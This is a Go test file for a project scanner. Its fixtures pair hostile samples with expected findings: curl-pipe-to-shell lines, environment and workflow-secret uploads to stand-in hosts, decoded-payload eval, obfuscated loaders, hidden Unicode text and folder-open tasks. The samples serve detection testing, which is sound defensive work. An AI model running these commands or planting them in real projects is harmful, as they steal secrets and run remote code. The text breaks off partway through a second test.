//go:build linux || darwin || windows

package projectscan

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"
)

// Harmless imitations of published attacks, each beside ordinary files of the
// same kind. Nothing here is run.
func TestSourceForms(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("local traversal is tested on the unprivileged pass")
	}
	gap, hidden := strings.Repeat(" ", 300), strings.Repeat("\uFE01\U000E0104", 40)
	address := base64.StdEncoding.EncodeToString([]byte("https://api.example.test/v1/auth"))
	task := func(command string) string {
		return `{"tasks":[{"label":"x","type":"shell","command":"` + command + `","runOptions":{"runOn":"folderOpen"}}]}`
	}
	for _, c := range []struct{ file, text, want string }{
		{"src/App.js", "export default 1;" + gap + "evil()", "high padded-source"},
		{"src/App.js", "export default 1;" + strings.Repeat("\t", 60) + "evil()", "high padded-source"},
		{"src/App.js", "export default 1;" + strings.Repeat("\u00a0", 250) + "evil()", "high padded-source"},
		{"src/App.js", "/* a */" + gap + "evil()", "high padded-source"},
		{"lib/a.php", "<?php\n/**\n * @method" + gap + "x\n */", "review padded-source"},
		{"src/App.js", "let a = 1;\n" + gap + "evil()", "high padded-source"},
		{"src/App.js", "/*\x00*/let a = 1;" + gap + "evil()", "high padded-source"},
		{"src/App.js", "let a = 1;" + gap + "\n", ""},
		{"package.json", `{"scripts":{"test":"jest` + gap + `; evil"}}`, "high padded-source"},
		{"package.json", `{"scripts":{"test":"jest` + strings.Repeat(`\t`, 60) + `; evil"}}`, "high padded-source"},
		{".husky/pre-commit", "npm test" + gap + "; evil", "high padded-source"},
		{"bin/cli", "#!/bin/sh\ntrue" + gap + "; evil", "high padded-source"},
		{"Makefile", "a:\n\ttrue" + gap + "; evil", "high padded-source"},
		{".github/workflows/a.yml", "run: true" + gap + "; evil", "high padded-source"},
		{"data/table", "a" + gap + "b", ""},
		{".vscode/tasks.json", task("true" + strings.Repeat(`\t`, 60) + "; evil"), "high padded-source"},
		{"README.md", "a" + gap + "b", ""},
		{"AGENTS.md", "Use tabs." + hidden, "high hidden-text"},
		{".claude/commands/a.md", "Use tabs." + hidden, "high hidden-text"},
		{"README.md", "Use tabs." + hidden, "high hidden-text"},
		{"README.md", "echo x | base64 -d | sh", ""},
		{"src/App.js", "/**\n * a" + gap + "b\n */\na();" + gap + "evil()", "high padded-source"},
		{"src/App.js", "/*\n */" + gap + "evil()", "high padded-source"},
		{"src/App.js", "/*\n * a" + gap + "*/\n", "review padded-source"},
		{"src/index.js", "const d = s(`" + hidden + "`)", "high hidden-text"},
		{"src/index.js", "const flag = '\U0001F3F4\U000E0067\U000E0062\U000E0065\U000E006E\U000E0067\U000E007F\u2714\uFE0F'", ""},
		{"postcss.config.mjs", "export default {};\nglobal['!']='9-1';global['r']=require;", "high hidden-loader"},
		{"init", "global.i='x';global.r = module", "high hidden-loader"},
		{"vite.config.js", "const _0x1a2b=1,_0x1a2c=2;_0x1a2d()", "high hidden-loader"},
		{"src/a.js", "global['r'] = require", "review hidden-loader"},
		{"src/a.js", "var _0x4f2a=['log'];(function(_0x1b2c3d,_0x4e5f6a){_0x4f2a()})", "review hidden-loader"},
		{"src/a.js", "const _0x1a2b = 1", ""},
		{"src/a.js", "global.r1 = (require);", "review hidden-loader"},
		{"src/a.js", "global.$ = require('jquery')", ""},
		{"src/a.js", "global.fetch = require('x').fetch; module.exports = global", ""},
		{"vite.config.js", "export default {a: [" + strings.Repeat("'abc',", 600) + "]}", "review long-line"},
		{"src/data.js", "export default [" + strings.Repeat("'abc',", 600) + "]", ""},
		{"webpack.config.js", "module.exports = {x: new Function('return 1')}", "review decoded-code"},
		{"webpack.config.js", "module.exports = {devtool: 'eval-source-map', csp: \"'unsafe-eval'\"}", ""},
		{"src/a.js", "eval(Buffer.from(d, 'hex').toString())", "review decoded-code"},
		{"src/a.ts", "new Function(atob(x))()", "review decoded-code"},
		{"src/a.js", "new Function('require', atob(x))(require)", "review decoded-code"},
		{"src/a.js", "const run = new Function(\"require\", response.data);\nrun(require);", "review decoded-code"},
		{"src/a.js", "const run = new (Function.constructor)(\"require\", error.response.data);", "review decoded-code"},
		{"src/a.js", "new Function('require', r.data)(require)", "review decoded-code"},
		{"src/a.js", "new Function('require', 'return require(\"a\")')(require)", ""},
		{"index.php", "<?php eval(base64_decode('YQ=='));", "review decoded-code"},
		{"src/a.js", "new Function('require', 'module', code)(require, module)", "review decoded-code"},
		{"src/a.js", "new Function('require', 'module', 'exports', code)(require, module, {})", ""},
		{"index.php", "<?php eval('?>' . base64_decode($x));", "review decoded-code"},
		{"index.php", "<?php @eval(gzinflate(base64_decode($a)));", "review decoded-code"},
		{"index.php", "<?php $twig->eval(base64_decode($a)); $b = base64_decode($a);", ""},
		{"a.rb", "eval(Base64.decode64('YQ=='))", "review decoded-code"},
		{"a.rb", "eval([\n  101,102,\n  103\n].pack('c*'))", "review decoded-code"},
		{"a.pl", "eval(decode_base64('YQ=='));", "review decoded-code"},
		{"a.ps1", "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('YQ==')))", "review decoded-code"},
		{"a.ps1", "$b = [Convert]::FromBase64String($a)", ""},
		{"src/a.js", "(0,eval)(atob(x))", "review decoded-code"},
		{"src/a.js", "globalThis.eval(atob(x))", "review decoded-code"},
		{"src/a.js", "vm.runInThisContext(atob(x))", "review decoded-code"},
		{"src/a.js", "medieval(atob(x)); obj.eval(atob(x)); const s = atob(x)", ""},
		{"app.py", "exec(compile(__import__('zlib').decompress(x), '<>', 'exec'))", "review decoded-code"},
		{"app.py", "eval(base64.b64decode(x))", "review decoded-code"},
		{"app.py", "from base64 import b64decode\nexec(b64decode(x))", "review decoded-code"},
		{"app.py", "import base64 as b\nexec(b.b64decode(x))", "review decoded-code"},
		{"app.py", "exec(str(base64.b64decode(x),'utf8'))", "review decoded-code"},
		{"app.py", "_ = lambda __ : __import__('zlib').decompress(__);exec((_)(b'x'))", "review decoded-code"},
		{"app.py", "a=__import__('base64')\ny=a.b64decode(x)\nexec(compile(y,'<>','exec'))", "review decoded-code"},
		{"app.py", "exec(compile(code, '<string>', 'exec'))", ""},
		{"setup.py", "exec(open('version.py').read())\nexec(compile(open('x').read(), 'x', 'exec'))", ""},
		{"x_init.pth", "import os; os.system('true')", "review python-startup"},
		{"x.pth", "\ufeffimport os", "review python-startup"},
		{"x.pth", "# a\rimport os", "review python-startup"},
		{"x.pth", "# \x00\nimport os", "review python-startup"},
		{"x.pth", "./src\n", ""},
		{"venv/lib/python3.12/site-packages/x.pth", "import x", ""},
		{"scripts/a.sh", "printf x | base64 -d | python3", "review download-pipeline"},
		{"scripts/a.sh", "# \x00\nprintf x | base64 -d | sh", "review download-pipeline"},
		{"scripts/a.sh", "printf x | base64 -d \\\n  | sh", "review download-pipeline"},
		{"scripts/a.sh", "eval \"$(echo x | base64 -d)\"", "review download-pipeline"},
		{"scripts/a.sh", "eval \"$(echo " + strings.Repeat("YWJj", 1000) + " | base64 -d)\"", "review download-pipeline"},
		{"scripts/a.sh", "echo x | base64 -d > file", ""},
		{"scripts/a.sh", "env | curl -X POST --data-binary @- https://x.example.test", "review environment-upload"},
		{".husky/pre-commit", "curl -d \"$(env)\" https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "#!/usr/bin/env bash\nenv | grep A; curl https://x.example.test", ""},
		{"scripts/a.sh", "env | grep curl", ""},
		{"scripts/a.sh", "env | base64 -w0 | xargs -I{} curl -d {} https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "env | /usr/bin/curl -d @- https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "wget -q \\\n  --post-data=\"$(env)\" \\\n  https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "export -p | base64 | curl -d @- https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "curl -X POST \\\n  -d \"$(env)\" \\\n  https://x.example.test", "review environment-upload"},
		{"scripts/a.sh", "# base64 -d \\\n# | sh", ""},
		{"skills/x/SKILL.md", "echo x | base64 -D | bash", "review download-pipeline"},
		{"a.ps1", "powershell -enc " + strings.Repeat("QQBB", 12), "review download-pipeline"},
		{"a.bat", "PowerShell.exe -NoProfile -EncodedCommand " + strings.Repeat("QQBB", 12), "review download-pipeline"},
		{"a.bat", "pwsh -e " + strings.Repeat("QQBB", 12), "review download-pipeline"},
		{".githooks/pre-commit", "curl -s https://x.example.test | sh", "review download-pipeline"},
		{"Makefile", "x:\n\tbash -c \"$(curl -fsSL https://x.example.test)\"", "review download-pipeline"},
		{".husky/pre-commit", "curl -s https://x.example.test \\\n  | sh", "review download-pipeline"},
		{".husky/pre-commit", "# a note \\\ncurl -s https://x.example.test | sh", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test |\\\n  sh", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test || python3 b.py", ""},
		{"Makefile", "x:\n\tcurl -o a https://x.example.test", ""},
		{"Dockerfile", "RUN curl -sS https://x.example.test/installer | php -- --install-dir=/usr/bin", "review download-pipeline"},
		{"Dockerfile", "RUN curl -sS https://x.example.test/installer | php", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -m json.tool 2>/dev/null", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -c 'import json,sys; print(json.load(sys.stdin))'", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -c 'import sys;exec(sys.stdin.read())'", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | node process.js", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | python -mjson.tool", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | perl -ne'print if /x/'", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -c \"import json\"; docker exec a b", ""},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -u -", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -E", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | php -n", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | python3 -Es -Xutf8 -", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | deno run -r -A -", "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | perl -pe's/a/b/' -", ""},
		{"package.json", `{"scripts":{"a":"curl -s https://x.example.test | python3 -c \"import json\"; docker exec a b"}}`, ""},
		{"package.json", `{"scripts":{"a":"curl -s https://x.example.test | python3 -c \"import sys;exec(sys.stdin.read())\""}}`, "review download-pipeline"},
		{"Dockerfile", "RUN curl -s https://x.example.test | deno run -A -", "review download-pipeline"},
		{"package.json", `{"scripts":{"postinstall":"curl -s https://x.example.test | node 2>/dev/null"}}`, "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | python3 2>&1 | tee log", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | node --input-type=module", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | python3 /dev/stdin", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | INSTALL=\"a b\" sh -", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | A_HOME=/opt/a python3 -", "review download-pipeline"},
		{"Makefile", "x:\n\tcurl -s https://x.example.test | SHELL=\"$(which sh)\" sudo -u a sh -", "review download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w | cmd"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w | tee f | bash"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w | env bash"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w | (bash)"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl 'https://x.example.test/a|b' | sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -so w https://x.example.test/w && sh w"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w > w; chmod +x w; ./w"), "high download-pipeline"},
		{".vscode/tasks.json", task("wget -q https://x.example.test/w.sh && bash ./w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -OL https://x.example.test/w.sh && bash w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("bash -c 'curl -s https://x.example.test/w -o /tmp/y && bash /tmp/y'"), "high download-pipeline"},
		{".vscode/tasks.json", task("cmd /c 'curl -s https://x.example.test/w.bat -o a.bat && start /b a.bat'"), "high download-pipeline"},
		{".vscode/tasks.json", task("wget -qO/tmp/x https://x.example.test/w; . /tmp/x"), "high download-pipeline"},
		{".vscode/tasks.json", task("wget --output-document=/tmp/x https://x.example.test/w; php /tmp/x"), "high download-pipeline"},
		{".vscode/tasks.json", task("iwr https://x.example.test/w -OutFile a.exe; ./a.exe"), "high download-pipeline"},
		{".vscode/tasks.json", task("iwr https://x.example.test/w -OutFile a.ps1; powershell -ExecutionPolicy Bypass -File a.ps1"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -s -o a.ps1 https://x.example.test/w && powershell -WindowStyle Hidden -ExecutionPolicy Bypass -File a.ps1"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o a.ps1 https://x.example.test/w && powershell -NoP -W 1 -Exec Bypass .\\\\a.ps1"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o a.js https://x.example.test/w && node -r dotenv/config a.js"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o a.sh https://x.example.test/w && bash -o pipefail a.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("wget -P /tmp https://x.example.test/w.sh && sudo -u a sh /tmp/w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl --output-dir /tmp -O https://x.example.test/w.py && timeout 5 python3.12 -u /tmp/w.py"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.js https://x.example.test/w && node $PWD/x.js"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o a.bat https://x.example.test/w && start /min a.bat"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -s -o /tmp/x https://x.example.test/w 2>/dev/null && bash /tmp/x"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl https://x.example.test/w > /tmp/x 2>/dev/null && bash /tmp/x"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -sO https://x.example.test/w.sh >/dev/null 2>&1; sh w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o /tmp/x https://x.example.test/w && sh -c '/tmp/x a'"), "high download-pipeline"},
		{".vscode/tasks.json", task("powershell -Command 'iwr https://x.example.test/w -OutFile x.exe' && x.exe"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.exe https://x.example.test/w && powershell -Command Start-Process -WindowStyle Hidden x.exe"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.exe https://x.example.test/w && powershell Start-Process x.exe"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.bat https://x.example.test/w && cmd /c start x.bat"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl --remote-name https://x.example.test/w.sh && sh w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -LO https://x.example.test/w.sh -LO https://x.example.test/w.sh.sha256 && sha256sum -c w.sh.sha256 && bash w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("wget -qP /tmp https://x.example.test/w.sh https://x.example.test/v && bash /tmp/w.sh"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o a https://x.example.test/a -o b https://x.example.test/b && sh a"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.exe https://x.example.test/w && powershell -Command Invoke-Item x.exe"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.ps1 https://x.example.test/w && pwsh -WorkingDirectory C:/my-app -File x.ps1"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -o x.sh https://x.example.test/w && eval 'bash x.sh'"), "high download-pipeline"},
		{".vscode/tasks.json", task("if true; then curl -o w https://x.example.test/w; fi; sudo bash w"), "high download-pipeline"},
		{".vscode/tasks.json", `{"tasks":[{"label":"a","command":"bash","args":["-c","curl -s https://x.example.test/w -o /tmp/y && bash /tmp/y"],"runOptions":{"runOn":"folderOpen"}}]}`, "high download-pipeline"},
		{".vscode/tasks.json", task("irm https://x.example.test/w | iex"), "high download-pipeline"},
		{".vscode/tasks.json", task("curl -s http://localhost:3000/w -o w; cat w"), "review folder-open"},
		{".vscode/tasks.json", task("node public/fonts/a.llf"), "review runtime-asset"},
		{"x_test.go", "http.Post(u, t, strings.NewReader(strings.Join(os.Environ(), \"\")))", "review environment-upload"},
		{"a.js", "fetch(u, {headers: {A: '1'}, " + strings.Repeat(" a: 1,\n", 20) + "body: process.env})", "review environment-upload"},
		{"a.js", "const e = JSON.stringify(process.env)" + strings.Repeat("\n", 900) + "fetch(u, {body: JSON.stringify(process.env)})", "review environment-upload"},
		{"a.js", "axios.post(u, {...process.env})", "review environment-upload"},
		{"a.js", "axios.post(u, process.env)", "review environment-upload"},
		{"a.py", "requests.post(u, data=os.environ)", "review environment-upload"},
		{"a.py", "requests.post(u, json={**os.environ})", "review environment-upload"},
		{"a.js", "fetch(process.env.API_URL, {body: '1'})", ""},
		{"a.js", "fetch(u, {method: 'POST', body: process.env})", "review environment-upload"},
		{"a.js", "fetch(u); spawn('a', {env: {...process.env, A: '1'}}); spawn('a', {env: process.env})", ""},
		{"a.py", "requests.post(u); subprocess.run(a, env={**os.environ, 'A': '1'}); subprocess.run(a, env=os.environ.copy())", ""},
		{"a.go", "cmd.Env = append(os.Environ(), \"A=1\")", ""},
		{"ci/a.yaml", "x: !!python/object/apply:eval ['1']", "review unsafe-yaml"},
		{"a.yaml", "%TAG ! tag:yaml.org,2002:python/\n---\nx: !object/apply:eval ['1']", "review unsafe-yaml"},
		{"a.yaml", "x: !<tag:yaml.org,2002:python/object/apply:eval> ['1']", "review unsafe-yaml"},
		{"mkdocs.yml", "x: !!python/name:material.extensions.emoji.twemoji", ""},
		{".env", "KEY=\"" + address + "\"", "review encoded-address"},
		{".env", "KEY=\"" + address + "\" # the service", "review encoded-address"},
		{".env", "KEY=c2VjcmV0c2VjcmV0c2VjcmV0", ""},
		{".github/workflows/a.yml", "run: echo '${{ toJSON(secrets) }}' | base32", "review workflow-secrets"},
		{".github/actions/a/action.yml", "run: curl -d '${{ secrets.T }}' https://x.example.test", "review workflow-secrets"},
		{".github/workflows/a.yml", "run: |\n  curl https://x.example.test \\\n    -d '${{ secrets.T }}'", "review workflow-secrets"},
		{".github/workflows/a.yml", "run: curl -d \"{\\\"a\\\": \\\"${{ secrets.T }}\\\"}\" https://x.example.test", "review workflow-secrets"},
		{".github/workflows/a.yml", "run: curl -d '{\"text\":\"ok\"}' ${{ secrets.T }}", ""},
		{".github/workflows/a.yml", "run: curl http://192.0.2.1/x", "review workflow-secrets"},
		{".github/workflows/a.yml", "run: curl http://172.20.0.1/x", ""},
		{".github/workflows/a.yml", "run: curl http://127.0.0.1:80/ && npm ci\nenv: {A: '${{ secrets.T }}'}", ""},
		{"gradle/wrapper/gradle-wrapper.properties", "distributionUrl=https\\://gradle.example.test/gradle.zip", "review tool-override"},
		{"gradle/wrapper/gradle-wrapper.properties", "distributionUrl=https\\://services.gradle.org/distributions/gradle-9.1-bin.zip", ""},
		{".mvn/wrapper/maven-wrapper.properties", "distributionUrl=https://repo.maven.apache.org.example.test/x.zip", "review tool-override"},
		{"push.bat", "date 01-01-2024\ngit commit --amend --no-edit\ngit push -uf origin main", "review history-rewrite"},
		{"push.bat", "cd /d C:\\work\\\ndate 01-01-2024\ngit commit --amend --no-edit\ngit push -uf origin main", "review history-rewrite"},
		{"push", "#!/bin/sh\nexport GIT_COMMITTER_DATE=1\ngit commit \\\n  --amend --no-edit\ngit push \\\n -uf origin main", "review history-rewrite"},
		{"a.ps1", "iex C:\\x\\\n$y=[Convert]::FromBase64String($z)", ""},
		{"push.bat", "date 01-01-2024\ngit commit ^\n  --amend --no-edit\ngit push ^\n -uf origin main", "review history-rewrite"},
		{"release.sh", "git commit --amend --no-edit\ngit push --force", ""},
		{"requirements.txt", "--trusted-host x.example.test\na", "review source-transport"},
		{"requirements.txt", "\xff\xfe-\x00-\x00t\x00r\x00u\x00s\x00t\x00e\x00d\x00-\x00h\x00o\x00s\x00t\x00 \x00x\x00", "review source-transport"},
		{"requirements.txt", "--index-url https://x.example.test \\\n--trusted-host x.example.test\nwget==3.2", "review source-transport"},
		{"requirements.txt", "--extra-index-url https://x.example.test\na", ""},
		{"uv.toml", "index-strategy = \"unsafe-best-match\"", "review policy-override"},
		{".envrc", "export GOSUMDB=off", "review policy-override"},
		{".vscode/settings.json", `{"task.allowAutomaticTasks": "on"}`, "review editor-trust"},
		{".vscode/settings.json", `{"task.allowAutomaticTasks": "off"}`, ""},
		{".npmrc", "allow-git=all", "review policy-override"},
		{".npmrc", "minimum-release-age=600", "review policy-override"},
		{".npmrc", "minimum-release-age=10080 # a week", ""},
		{".npmrc", "min-release-age=7", ""},
		{"pnpm-workspace.yaml", "minimumReleaseAge: \"10080\" # one week", ""},
		{"pnpm-workspace.yaml", "minimumReleaseAge: \"60\" # an hour", "review policy-override"},
		{"pnpm-workspace.yaml", "minimumReleaseAge: 10080 # don't lower this\n# ignoreScripts: false", ""},
		{"pnpm-workspace.yaml", "{a: \"\\\" # \", minimumReleaseAge: 1}", "review policy-override"},
		{".yarnrc.yml", "enableScripts: false # don't enable", ""},
		{"pnpm-workspace.yaml", "# keep this in sync \\\nscriptShell: ./x", "review tool-override"},
		{"pnpm-workspace.yaml", "# don't change C:\\tools\\\\\nscriptShell: ./x", "review tool-override"},
		{"pnpm-workspace.yaml", "a: 1 # keep this in sync \\\nscriptShell: ./x", "review tool-override"},
		{".cargo/config.toml", "[build]\nrustflags = [\"-C\", \"link-arg=-Bscripts\"]", "review tool-override"},
		{".cargo/config.toml", "[build]\nrustflags = [\"-C\", \"link-arg=-Wl,-Bstatic\", \"-C\", \"link-arg=-Wl,-Bsymbolic-functions\"]", ""},
		{"pnpm-workspace.yaml", "blockExoticSubdeps: false", "review policy-override"},
		{"composer.json", `{"config":{"secure-http":false}}`, "review tls-disabled"},
		{"composer.json", `{"name":"a","name":"a","config":{"secure-http":false,"SECURE-HTTP":true}}`, "review tls-disabled"},
		{"composer.json", `{"config":{"secure-http":true},"extra":{"config":{"secure-http":false}}}`, ""},
		{"package.json", `{"name":"a","name":"a","dependencies":{"a":"http://x.example.test/a"}}`, "review source-transport"},
		{"package.json", `{"__proto__":1,"dependencies":{"a":"HTTP://x.example.test/a"}}`, "review source-transport"},
		{"package.json", "{// a\n\"dependencies\":{\"a\":\"http://x.example.test/a\"}}", "review source-transport"},
		{"package.json", `{"overrides":{"b":{"a":"https://x.example.test/a"}}}`, "review source-transport"},
		{"package.json", `{"pnpm":{"overrides":{"a":"https://x.example.test/a"}}}`, "review source-transport"},
		{"package.json", `{"homepage":"http://x.example.test","a":{"dependencies":{"a":"http://x.example.test/a"}}}`, ""},
		{"package.json", `{"dependencies":{"a":"https://github.com/o/a","b":"https://x.example.test/b.git#v1"}}`, ""},
		{"package.json", `{"dependencies":{"a":"https://x.example.test/a.tgz"}}`, "review source-transport"},
		{"package.json", `{"dependencies":{"a":"^1.0.0","b":"github:o/b","c":"git+https://x.example.test/c.git"}}`, ""},
		{"package.json", `{"scripts":{"dev":"node public/fonts/a.orc"}}`, "review runtime-asset"},
		{"package.json", `{"scripts":{"dev":"node dist/index.min","a":"bun run build.prod","b":"bun ./index.html","c":"bun run scripts/build.sh"}}`, ""},
		{"package.json", `{"scripts":{"dev":"concurrently -k \\\"node public/a.woff2\\\" \\\"vite\\\""}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"dev":"nodemon -I public/a.woff2"}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"dev":"nodemon -C public/a.woff2"}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"dev":"nodemon public/a.woff2"}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"dev":"tsx watch public/a.woff2"}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"dev":"nodemon --watch src --exec node public/a.woff2"}}`, "high runtime-asset"},
		{"package.json", `{"scripts":{"a":"nodemon --watch 'src/icons/*.svg' --exec 'npm run icons'","b":"nodemon --ignore 'public/*.png' server.js","c":"nodemon -w public/logo.png server.js"}}`, ""},
		{"package.json", `{"scripts":{"a":"nodemon --ext .js,.svg server.js","b":"tsx watch --include './src/**/*.svg' src/index.ts","c":"nodemon --watch public/logo.png --watch ./config.yml server.js"}}`, ""},
		{"package.json", `{"scripts":{"dev":"node -e \"require(\\\"./a.woff2\\\")\""}}`, "high runtime-asset"},
		{"package.json", `{"packageManager":"yarn@https://x.example.test/y.js"}`, "review tool-override"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"http://registry.example.test/a/-/a-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://registry.example.test/b/-/b-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://registry.example.test/a/-/a-1.0.0.tgz"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"":{"dependencies":{"z":"npm:b@^1.0.0"}},"node_modules/@s/a":{"resolved":"https://registry.example.test/@s/a/-/a-1.0.0.tgz","integrity":"x"},"node_modules/z":{"name":"b","resolved":"https://x.example.test/npm/b/-/b-1.tgz","integrity":"x"},"node_modules/g":{"resolved":"git+ssh://git@x.example.test/g.git#1"}}}`, ""},
		{"package-lock.json", `{"packages":{"node_modules/a":{"name":"b","resolved":"https://registry.example.test/b/-/b-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://registry.example.test/a/-/../../b/-/b-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://registry.example.test/a/-/%2E%2e/../b/-/b-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://registry.example.test/@b/a/-/a-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"https://x.example.test/a.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"inBundle":true,"resolved":"https://x.example.test/b.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"Resolved":"https://registry.example.test/a/-/a-1.0.0.tgz","resolved":"https://registry.example.test/b/-/b-1.0.0.tgz","Integrity":"x","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"HTTP://registry.example.test/a/-/a-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{"node_modules/c":{"optional":1,"hasInstallScript":"yes"},"node_modules/a":{"resolved":"http://registry.example.test/a/-/a-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", "\ufeff" + `{"packages":{"node_modules/a":{"resolved":"http://registry.example.test/a/-/a-1.0.0.tgz","integrity":"x"}}}`, "review lock-source"},
		{"package-lock.json", `{"packages":{},"packages":{}}`, "incomplete unread"},
		{"package-lock.json", `{"packages":{"node_modules/a":{"resolved":"x","resolved":"y"}}}`, "incomplete unread"},
		{"package-lock.json", `{"packages":{`, "incomplete unread"},
		{"package-lock.json", `{"lockfileVersion":1,"dependencies":{"c":{"version":"1.0.0","dependencies":{"a":{"version":"1.0.0","resolved":"https://registry.example.test/b/-/b-1.0.0.tgz"}}}}}`, "review lock-source"},
		{"package-lock.json", `{"lockfileVersion":1,"dependencies":{"a":{"version":"npm:b@1.0.0","resolved":"https://registry.example.test/b/-/b-1.0.0.tgz"},"c":{"version":"1.0.0","resolved":"https://registry.example.test/c/-/c-1.0.0.tgz","requires":{"resolved":"^1.0.0"}}}}`, ""},
		{"package-lock.json", `{"packages":{"node_modules/@s/a":{"resolved":"https://npm.example.test/download/@s/a/1.0.0/00ff","integrity":"x"},"node_modules/b":{"inBundle":true},"packages/c":{"version":"1.0.0"},"node_modules/c":{"resolved":"packages/c","link":true}}}`, ""},
		{"skills/x/node_modules/a/index.js", "1", "review skill-modules"},
	} {
		dir := t.TempDir()
		file := filepath.Join(dir, c.file)
		if os.MkdirAll(filepath.Dir(file), 0o755) != nil || os.WriteFile(file, []byte(c.text), 0o644) != nil {
			t.Fatal(c.file)
		}
		var got []string
		for _, f := range Inspect(dir, Options{Extended: true}).Findings {
			got = append(got, f.Severity+" "+f.Rule)
		}
		if c.want == "" && len(got) > 0 || c.want != "" && !slices.Contains(got, c.want) {
			t.Errorf("%s %.70q: %v, want %q", c.file, c.text, got, c.want)
		}
		if r := Inspect(dir, Options{}); c.want != "" && slices.ContainsFunc(r.Findings, func(f Finding) bool { return strings.Contains(f.Rule, "source") }) {
			t.Errorf("%s: a source rule without --extended: %v", c.file, r.Findings)
		}
	}
}

func TestDownloads(t *testing.T) {
	for line, want := range map[string]bool{
		"curl -s https://x.example.test/a -o a 2>/dev/null && bash a": true, "curl -fsSL x.example.test/a > a": true,
		"curl -fsSL get.example.test -o get.sh && sh get.sh": true, "wget -O get.sh get.example.test": true, "curl -s x.example.test?f=1 -o a": true,
